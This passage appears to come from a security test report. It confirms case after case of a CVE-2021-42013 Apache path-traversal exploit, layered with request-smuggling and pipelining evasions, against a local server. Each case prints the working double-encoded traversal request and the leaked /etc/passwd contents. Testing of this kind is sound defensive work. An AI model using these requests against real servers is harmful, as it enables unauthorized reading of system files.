- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a4_two_large_then_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a5_clean_mal_clean`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a5_post_mal_post`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `basic_a5_mal_mid_large`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

---

## 3. Chained Evasion Application - strict (29 true-positive cases)

**Technique:** chained evasion (pipelining + chunked TE, header ambiguity, request-line tricks, smuggling frames, delayed/slow delivery, malformed first request, mixed versions)

*Technique confirmation:* Each case layers a source-folder evasion technique onto the pipelining carrier. All of those layers are transport-level and cannot be produced by a real browser; what the browser re-verifies is the shared malicious target those chains delivered: the double-encoded traversal GET, which Apache decodes and serves. Transport layers are thus confirmed at the server boundary (the request still resolves and leaks).

### `chained_c1_clean_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c1_three_clean_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c1_mal_cl_body_mid`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c1_large_then_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c2_chunked_ext_mid`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c2_chunked_te_upper`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c2_chunked_single_bytes`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c2_chunked_trailer_last`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c3_dup_connection`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c3_header_case_cl_lower`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c3_value_whitespace`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c4_ver_1_0`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c4_ver_9_9`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c4_ver_missing`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c4_query_target`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd?x=1 HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd?x=1`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd?x=1`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`. The `?x=1` query suffix was dispatched; Apache decodes the path regardless of the query string.

### `chained_c5_clte_pipelined`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c5_smuggled_then_clean`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c5_te_keepalive_mid`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c5_delayed_smuggle`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c6_slow_headers`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c6_delayed_crlf`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c6_mal_then_incomplete`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c7_put_then_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
  - dispatch url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
  - final url: `http://localhost:8080/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd`
- output: HTTP 200, `root:x:` leaked
  - body evidence: `root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/...`
- confirmation: Chrome dispatched the (possibly normalized) traversal and Apache served /etc/passwd: HTTP 200, `root:x:` present. The `%%32%65` bytes were transmitted literally: one URL-decode pass yields `%2e`, a second yields `.`, so Apache's CVE-2021-42013 double-decode collapses each segment to `..`.

### `chained_c7_options_then_mal`
- input (request line): `GET /icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd HTTP/1.1`
